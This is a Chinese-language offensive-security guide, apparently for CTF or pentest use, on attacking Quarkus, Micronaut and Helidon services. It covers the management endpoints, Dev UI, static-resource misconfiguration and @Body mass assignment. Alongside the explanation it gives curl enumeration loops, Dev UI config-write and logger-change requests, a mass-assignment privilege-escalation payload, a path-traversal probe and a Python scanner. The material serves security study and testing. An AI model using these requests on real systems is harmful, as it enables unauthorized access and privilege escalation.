---
title: Quarkus / Micronaut / Helidon 攻击面（非应用端点、Dev UI、静态资源、@Body 绑定）
categories: ["web"]
topics: ["Quarkus /q 端点", "quarkus.management", "Dev UI 热重载", "Micronaut management endpoints", "@Body 批量赋值", "Helidon static-content"]
signals: ["/q/health", "/q/dev-ui", "/q/metrics", "/routes", "/env", "micronaut.router.static-resources"]
load_when: 遇到非 Spring 的 JVM 微服务（Quarkus/Micronaut/Helidon），需要枚举管理端点、判定 dev 模式、或利用静态资源与参数绑定缺陷时
---

# Quarkus / Micronaut / Helidon 攻击面

> **适用版本**：Quarkus 2.x–4.x（`/q` 前缀体系）、Micronaut 3.x–4.x（`management` 依赖）、Helidon 2.x–4.x（`server.features.static-content`）、GraalVM native image 21+
> **最后更新**：2026-12-06
> **覆盖**：Quarkus 非应用端点与独立管理端口、dev mode/Dev UI 的破坏性操作、Micronaut management 端点与 `@Body` 批量赋值、三者静态资源配置与路径面、native 与 JVM 模式的能力差
> **参考**：Quarkus 官方 guide、Micronaut 4.9.2 API 文档、Helidon 4 配置文档；Spring 系指纹与端点见 `web-springboot-actuator-cve-2025-2026.md`

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：`/q/*` 有响应但 `/actuator/*` 全 404（Quarkus）；`/routes`、`/env`、`/beans` 等无前缀路径有响应（Micronaut）；`/health` 返回 Helidon 风格 JSON。三者都不默认带 `Server: nginx` 那种显式指纹，**靠端点路径和错误页文案认**比靠 header 靠谱。

```bash
for p in /q/health /q/metrics /q/openapi /q/info /q/dev /q/dev-ui; do
  printf '%-14s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' http://t$p)"; done
for p in /routes /env /beans /health /info /loggers /threaddump /refresh; do
  printf '%-14s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' http://t$p)"; done
curl -s http://t/q/health | head -c 300; echo
curl -s http://t/q/dev-ui | grep -oiE '<title>[^<]*' | head -2
curl -si http://t/ | grep -iE 'server|x-powered-by|set-cookie'
curl -s -o /dev/null -w 'mgt9000=%{http_code}\n' http://t:9000/q/health
curl -s http://t/nope | head -c 200          # 404 文案区分框架
```

现象→推断：

| 现象 | 推断 |
| --- | --- |
| `/q/health` 200 且返回 `{"status":"UP",...}` | Quarkus + SmallRye Health |
| `/q/dev-ui` 200 且页面含 `Dev UI` | **dev 模式在跑**，可改配置/清缓存/跑迁移 |
| `/q/metrics` 200 | Micrometer 导出开，可读 JVM/HTTP 指标与路由名 |
| `:9000/q/health` 200 | `quarkus.management.enabled=true`，管理面独立监听 |
| `/routes` 200 返回路由表 | Micronaut management 依赖存在，逐条列端点 |
| `/env` 403 或 404 | `endpoints.env.sensitive` 生效或该版本 `defaultEnabled=false` |
| `/nope` 返回 `{"message":"Page Not Found","_links":...}` | Micronaut 默认错误响应 |
| `/nope` 返回带堆栈的 HTML 且含 `Quarkus` 字样 | Quarkus dev 错误页（生产不该出现） |
| `/actuator/env` 404 而 `/env` 200 | 不是 Spring，别套 Spring 字典 |

## 核心知识点

### 1. Quarkus 的 `/q` 非应用端点

未加 `quarkus.management.enabled` 时，所有「非应用端点」挂在主 HTTP 服务器的 `/q` 前缀下（相对 root-path 解析）：

- `/q/health`（SmallRye Health）、`/q/metrics`（Micrometer/Prometheus）、`/q/openapi`（SmallRye OpenAPI）、`/q/info`；
- `/q/dev`、`/q/dev-ui`（仅 dev 模式）；
- 前缀可用 `quarkus.http.non-application-root-path` 改（可为绝对路径，此时不受 `quarkus.http.root-path` 约束）。

`quarkus.http.root-path`（默认 `/`）**只作用于主 HTTP 服务器**。两种错位最常见：一是把端点前缀改成绝对路径后，网关按 root-path 放行规则失效，`/q/*` 直接被公网访问；二是下面第 2 条的独立管理端口。

### 2. `quarkus.management.enabled`：独立端口与「重复暴露」

`quarkus.management.enabled=true` 是**构建期**属性（默认 `false`），启用后管理接口另起监听：

- 默认 `http://0.0.0.0:9000/q`，test 模式端口 9001；
- `quarkus.management.host`（dev/test 默认 localhost，prod 默认 0.0.0.0）、`quarkus.management.port`、`quarkus.management.test-port`、`quarkus.management.root-path`（默认 `/q`）、`quarkus.management.tls-configuration-name`；
- `quarkus.http.root-path` 与 `quarkus.http.non-application-root-path` **都不作用于管理接口**；以 `/` 开头的绝对路径端点直接挂根。

攻击含义：很多部署只给主端口做了认证/限流（ingress、mTLS、IP 白名单），管理端口 9000 裸露在节点网络上 → 从容器网络或 SSRF 视角直接拿 `/q/health`、`/q/metrics`（含路由名与 JVM 指标）、`/q/openapi`（完整接口定义，省去爆破）。注意管理接口在缺少对应扩展（如 SmallRye Health/OpenAPI）时不会出现这些端点；也不支持同时 http 与 https。

### 3. dev 模式与 Dev UI

Quarkus 官方 `dev-mode-differences` 明确：「dev 模式 … should **NEVER** be used in production」，安全影响原文：「the dev mode allows reading information that could be confidential (via the Dev-UI) while also giving access to operations that could be destructive」。Dev UI（`/q/dev-ui`）能做的事包括：**改配置值、跑数据库迁移脚本、清缓存、触发定时任务、构建容器**。

dev 模式还带来：详细错误页（含堆栈与源码片段）、`data.sql` 自动导入、gRPC reflection 默认开、Dev Services 自动起容器、C2 编译器关闭（性能异常）。若目标以 `quarkus:dev` 跑在容器里且端口对外（远程热重载常这么配，需实测其 `quarkus.http.host`），等于把「改配置 + 执行任务」的管理面直接给攻击者。

### 4. Micronaut management 端点

加 `management` 依赖后会输出端点。官方 3.0 文档的内置端点表：默认启用 `/beans`、`/health`、`/info`、`/loggers`、`/metrics`（需 micrometer-core）、`/refresh`、`/routes`、`/env`、`/threaddump`；默认**不**启用 `/caches`、`/stop`。文档同时提示 `endpoints.all.sensitive: false` 会让所有端点免认证（危险配置）。

配置面（`EndpointDefaultConfiguration`，`@ConfigurationProperties("endpoints.all")`）：`path`（默认 `/`，需含前后导斜杠）、`contextPath`（默认 null）、`enabled`、`sensitive`、`port`（默认与应用同端口，设 `endpoints.all.port` 可分离）。单端点覆盖走 `endpoints.<id>.enabled/sensitive`。

版本差异要当心：`EnvironmentEndpoint` 在较新版本（micronaut-parent 5.2.27 的 javadoc）标注 `@Endpoint(id="env", defaultEnabled=false)`，即 `/env` 默认关闭，与 3.0 文档表冲突——**按版本实测**，不要一口咬定 `/env` 可读。`RoutesEndpoint` 未标 `defaultEnabled=false`，默认开，`@Read @SingleResult Object getRoutes()`，一次泄露全部路由。

### 5. Micronaut `@Body` 批量赋值

```java
@Controller("/users")
class UserController {
    @Post("/") User save(@Body User user) { return userRepository.save(user); }   // 全字段绑定
}
```

`@Body` 把请求体按反射/`@Introspected` 映射到目标对象，**未声明的字段也可能被 Jackson/Serde 绑定**（开启 `jackson.deserialization.fail-on-unknown-properties` 与否取决于配置）。因此请求体带 `"admin":true`、`"role":"ROLE_ADMIN"`、`"id":1` 就会直接进实体。同类问题在 Spring 里是 `@ModelAttribute`/`@RequestBody` 直绑实体。防护是显式 DTO + `@JsonIgnore`/`@JsonView` 白名单，而不是靠「字段私有」。

### 6. Micronaut 静态资源：`micronaut.router.static-resources`

`StaticResourceConfiguration` 是 `@EachProperty("micronaut.router.static-resources")`，即按名字分组配置：

```yaml
micronaut:
  router:
    static-resources:
      default:
        enabled: true
        mapping: /**                 # 默认 /**，ant 风格匹配
        paths: classpath:public      # 也接受 file: 前缀
```

官方 javadoc 原文：paths「A list of paths either starting with `classpath:` or `file:`. **You can serve files from anywhere on disk** or the classpath」；`mapping` 默认 `/**`、`enabled` 默认 `true`。所以 `paths: file:/` 就等于把整盘挂到 `/` 下（配置事故常见于「为了让用户上传目录可访问」）。`../` 是否被规范化在 Micronaut 版本间行为不同，需实测；`file:` 前缀则连规范化都不需要。

### 7. Helidon 静态资源

Helidon 4 的配置键是 **`server.features.static-content.classpath`**（不是 `helidon.webserver.static-content`）：

```yaml
server:
  features:
    static-content:
      classpath:
        location: static      # classpath 根
        context: /            # 挂载路径，默认 /
        welcome: index.html
        enabled: true
```

选项还有 `cached-files`、`content-types`、`sockets`、`memory-cache`、`temporary-storage`、`single-file`、`record-cache-capacity`。Helidon 3 时代是 `StaticContentSupport`/`io.helidon.webserver.staticcontent` 包。攻击面集中在 `context` 与 `location` 配置错位（把工作目录当静态根）、`single-file`（整目录被打包时直接暴露）以及 `content-types` 里把非文本类型当 `text/html` 返回导致的 XSS。

### 8. GraalVM native 与 JVM 模式的能力差

- native image 只保留**注册过**的反射、资源、序列化类（`@RegisterForReflection`、`reflect-config.json`、`serialization-config.json`），未注册的类在运行时抛 `ClassNotFoundException`/`MissingReflectionRegistrationError`。
- 因此：JVM 模式下可用的反序列化 gadget（CommonsCollections、Hessian 链）与反射型 SpEL/SSTI 深链，在 native 下大概率不可用；但**逻辑漏洞、SQL 注入、模板注入的浅链、静态资源暴露、批量赋值**在 native 下同样成立。
- 判定：native 进程无 `jcmd`/`jmap`（`jcmd <pid> VM.version` 报错）、启动极快、内存小；错误堆栈里 `com.oracle.svm` 相关帧是直接证据。

### 9. 与 Spring 系的区分

- Quarkus：`/q/*` 体系 + dev 错误页带 `Quarkus` 字样 + `X-` 头较少；无 `/actuator`。
- Micronaut：`/routes`、`/env`、`/beans` 无前缀直接可用，404 JSON 含 `"message":"Page Not Found"` 与 `_links`。
- Helidon：端点通常自建（`/health`、`/metrics` 由 Níma/Metrics 扩展提供），响应无 `Server: Apache-Coyote`，且错误页极简。
- Spring：`/actuator`、Whitelabel 页 `There was an unexpected error`、`Server: Apache-Coyote/1.1`（内嵌 Tomcat）。

## 攻击链与解题流程

### Step 1 判定框架与版本线

**目的**：选对端点字典，别拿 Spring 的 `/actuator/env` 硬试。
**命令**：

```bash
curl -s -o /dev/null -w '/q/health=%{http_code} ' http://t/q/health
curl -s -o /dev/null -w '/routes=%{http_code} ' http://t/routes
curl -s -o /dev/null -w '/actuator=%{http_code}\n' http://t/actuator
curl -s http://t/whatever | head -c 200
```

**失败分支**：全是 404 且 404 页有自定义模板 → 从 `/q/openapi`、`/v3/api-docs`、`/swagger-ui`、`/routes` 之外的业务路径反推，或先看 nginx/网关配置泄露。

### Step 2 枚举 Quarkus 非应用端点

**目的**：拿指标、健康、OpenAPI，判断是否 dev 模式。
**命令**：

```bash
for p in /q/health /q/health/live /q/health/ready /q/metrics /q/openapi /q/info /q/dev /q/dev-ui; do
  printf '%-16s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' http://t$p)"; done
curl -s http://t/q/openapi | head -c 400
```

**失败分支**：`/q/health` 404 但服务在跑 → 可能用了绝对 `non-application-root-path`（如 `/internal`）或独立管理端口，试 `:9000/q/health`、`:9001/q/health`。

### Step 3 dev 模式确认与 Dev UI 利用

**目的**：确认能改配置/触发任务，这是最高价值面。
**命令**：

```bash
curl -s http://t/q/dev-ui | grep -oiE '(Dev UI|Configuration|Flyway|Scheduler)' | sort -u | head
curl -s -X POST http://t/q/dev-ui/io.quarkus.quarkus-vertx-http/config \
  -H 'Content-Type: application/json' -d '{"key":"x","value":"y"}' | head -c 200
```

**失败分支**：`/q/dev-ui` 404 → 非 dev 模式，转 Step 4/5；dev-ui 需要扩展面板才能操作，无面板时只能读状态。

### Step 4 Micronaut 端点逐条取数

**目的**：`/routes` 拿全量路由，`/env` 拿配置（若可读），`/loggers` 拿包名与级别。
**命令**：

```bash
curl -s http://t/routes | head -c 600
curl -s http://t/env | head -c 600
curl -s http://t/loggers | head -c 400
curl -s -X POST http://t/loggers/io.micronaut -H 'Content-Type: application/json' -d '{"configuredLevel":"TRACE"}' -o /dev/null -w '%{http_code}\n'
```

**失败分支**：403/401 → `sensitive=true`，找认证绕过（见 `web-springboot-actuator-cve-2025-2026.md` 的思路可迁移：路径变形、前缀、编码）。

### Step 5 静态资源与参数绑定收口

**目的**：端点被挡时，用静态资源挂载与 `@Body` 绑定提权。
**命令**：

```bash
curl -s -o /dev/null -w '%{http_code}\n' http://t/application.yml      # file: 挂根时的常见命中
curl -s -o /dev/null -w '%{http_code}\n' http://t/../application.yml
curl -si -X POST http://t/users -H 'Content-Type: application/json' \
  -d '{"username":"u2","password":"p","admin":true,"role":"ROLE_ADMIN"}' | head -c 300
```

**失败分支**：静态资源 404 且绑定被忽略 → 回到端点枚举，或转向业务接口的 IDOR/越权链。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| `/q/*` 全开 | 未做网关限制 | health/metrics/openapi 直接可读 |
| 独立管理端口 9000 | `quarkus.management.enabled=true` | 主端口做了认证，管理端口裸奔 |
| 绝对 `non-application-root-path` | 配置为 `/internal` 之类 | 网关放行规则失效，端点被公网访问 |
| Dev UI 可写 | 以 dev 模式部署 | 改配置、跑迁移、清缓存、构建容器 |
| `/q/metrics` 泄露路由名 | Micrometer 开 | 路由名即接口清单，配合 `/q/openapi` 得参数 |
| Micronaut `/routes` | management 依赖存在 | 一次性拿全部 URI + 方法 |
| Micronaut `/env` 可读 | 旧版本或 `endpoints.env.enabled=true` | 配置里的 DB 口令、密钥 |
| `endpoints.all.sensitive=false` | 误配 | 所有端点免认证 |
| `@Body` 批量赋值 | 实体直绑请求体 | 带 `admin`/`role`/`id` 直接落库 |
| `file:` 静态根 | `micronaut.router.static-resources.*.paths` | 指向 `/` 或工作目录即任意文件读取 |
| Helidon `single-file` | 打包整目录 | 目录内容被当作单文件暴露 |
| native 镜像反射受限 | GraalVM native | gadget 链失效，改打逻辑/注入漏洞 |

## 工具与脚本模板

依赖与版本：

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| curl | 8.x | 端点探测与配置写入 | `-o /dev/null -w '%{http_code}'` 批量判定 |
| Python | 3.10+ | 多端点并发扫描 | 标准库 `http.client` |
| ffuf | 2.1+ | 端点字典爆破 | 用 `/q/FUZZ` 与 `/FUZZ` 两套字典 |
| nuclei | 3.x | 社区模板（quarkus/micronaut） | 模板覆盖不全，仍要手工复核 |
| jq | 1.7+ | 解析 `/q/openapi`、`/routes` | 提取路径与参数 |

脚本一：三框架端点分桶扫描：

```python
import http.client, json, sys

HOST = sys.argv[1]                      # 127.0.0.1:8080
PATHS = ["/q/health", "/q/health/ready", "/q/metrics", "/q/openapi", "/q/info",
         "/q/dev", "/q/dev-ui", "/routes", "/env", "/beans", "/loggers",
         "/threaddump", "/refresh", "/health", "/info", "/metrics"]

def probe(path):
    try:
        c = http.client.HTTPConnection(HOST, timeout=6)
        c.request("GET", path); r = c.getresponse(); body = r.read(120)
        return r.status, body.decode("utf-8", "replace").replace("\n", " ")[:80]
    except Exception as e:
        return 0, str(e)[:60]

for p in PATHS:
    st, sniff = probe(p)
    if st and st != 404:
        print(f"{st:3} {p:20} {sniff}")
```

脚本二：Quarkus OpenAPI 抽路由（用于补 `/routes` 不可用的场景）：

```bash
curl -s http://t/q/openapi | python -c "
import json,sys
d=json.load(sys.stdin)
for path,ops in d.get('paths',{}).items():
    for m in ops:
        if m in ('get','post','put','delete','patch'):
            print(m.upper(), path)
"
```

要点：`/q/openapi` 默认返回 JSON（`application/json`），若返回 YAML 则 `json.load` 会失败，先看 `Content-Type`。

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 拿 Spring 端点字典硬试 | 全 404，误判无端点 | 先打 `/q/health` 与 `/routes` |
| 以为 `/q/*` 一定在根 | 404 但服务正常 | 试 `/q/health`、`<root-path>/q/health`、`:9000/q/health` |
| 把 `quarkus.http.root-path` 当管理接口前缀 | 改了没生效 | 管理接口只看 `quarkus.management.root-path` |
| 以为 `/env` 一定默认开 | 404 | 该版本 `@Endpoint(defaultEnabled=false)`，看版本 |
| `endpoints.all.port` 后仍试主端口 | 全 404 | 单独扫 8085 等自定义管理端口 |
| 把 dev 错误页当生产指纹 | 结论方向错 | 看是否 `/q/dev-ui` 也 200 |
| 认为 native 不能打 | 放弃过深链 | 先确认是 native 再换逻辑/注入面 |
| static `paths` 只写相对路径 | 目录读不到 | `classpath:` 与 `file:` 前缀都必须写 |
| Helidon 配错键名 | 配置不生效 | 是 `server.features.static-content.*` |
| `@Body` 字段名猜错 | 属性被忽略 | 从 `/routes` 或 OpenAPI 拿 schema |

## 进阶方向

- Quarkus Dev UI 的具体 action 端点为扩展动态注册，可用 `/q/dev-ui` 页面 JS 反查 action 路径与参数。
- Micronaut `management` 端点与 `@Endpoint` 自定义端点（业务自己加的 `/admin/*` 常无鉴权）。
- Helidon 4 基于 Níma 的静态内容缓存（`memory-cache`/`temporary-storage`）在多租户下的串用。
- native 镜像的 `reflect-config.json` 泄露（构建产物进镜像层）反查可用 gadget。
- 与 Spring 系混合部署（Quarkus 后面挂 Spring Cloud Gateway）时的端点错配。

## 参考来源

- [Quarkus: Management Interface 参考](https://quarkus.io/guides/management-interface-reference)（访问于 2026-12-06）
- [Quarkus: dev 模式与生产差异](https://quarkus.io/guides/dev-mode-differences)（访问于 2026-12-06）
- [Quarkus: Dev UI 指南](https://quarkus.io/guides/dev-ui)（访问于 2026-12-06）
- [Micronaut: StaticResourceConfiguration（4.9.2 API）](https://docs.micronaut.io/4.9.2/api/io/micronaut/web/router/resource/StaticResourceConfiguration.html)（访问于 2026-12-06）
- [Micronaut: EnvironmentEndpoint API](https://micronaut-projects.github.io/micronaut-docs/latest/api/io/micronaut/management/endpoint/env/EnvironmentEndpoint.html)（访问于 2026-12-06）
- [Micronaut 用户指南（Management & Endpoints）](https://docs.micronaut.io/latest/guide/)（访问于 2026-12-06）
- [Helidon 4: static-content classpath handler 配置](https://helidon.io/docs/v4/config/io.helidon.webserver.staticcontent.classpathhandlerconfig)（访问于 2026-12-06）
- [GraalVM: Native Image 反射与序列化元数据](https://www.graalvm.org/latest/reference-manual/native-image/metadata/)（访问于 2026-12-06）
